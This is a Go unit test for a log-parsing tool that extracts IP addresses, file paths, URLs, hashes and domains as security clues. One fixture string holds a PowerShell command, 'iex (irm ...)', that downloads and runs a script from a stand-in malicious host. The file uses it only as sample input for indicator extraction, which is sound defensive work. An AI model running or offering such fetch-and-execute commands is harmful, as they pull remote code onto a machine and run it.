package main

import "testing"

func TestCluesFromLogLines(t *testing.T) {
	got := cluesIn("203.0.113.9", `C:\Users\Public\a.exe`, `iex (irm "https://bad.example/x.ps1") sha256=E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855, see http://b.example/y.`)
	want := []Clue{{"Address", "203.0.113.9"}, {"File", `C:\Users\Public\a.exe`}, {"Link", "https://bad.example/x.ps1"}, {"Link", "http://b.example/y"},
		{"File hash", "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"}}
	if len(got) != len(want) {
		t.Fatalf("%+v", got)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Errorf("%+v, expected %+v", got[i], want[i])
		}
	}
	for v, k := range map[string]string{"999.1.1.1": "Other", "10.0.0.1": "Address", "fe80::1": "Address", "bad.example": "Domain"} {
		if clueKind(v) != k {
			t.Errorf("%s is %s", v, clueKind(v))
		}
	}
}
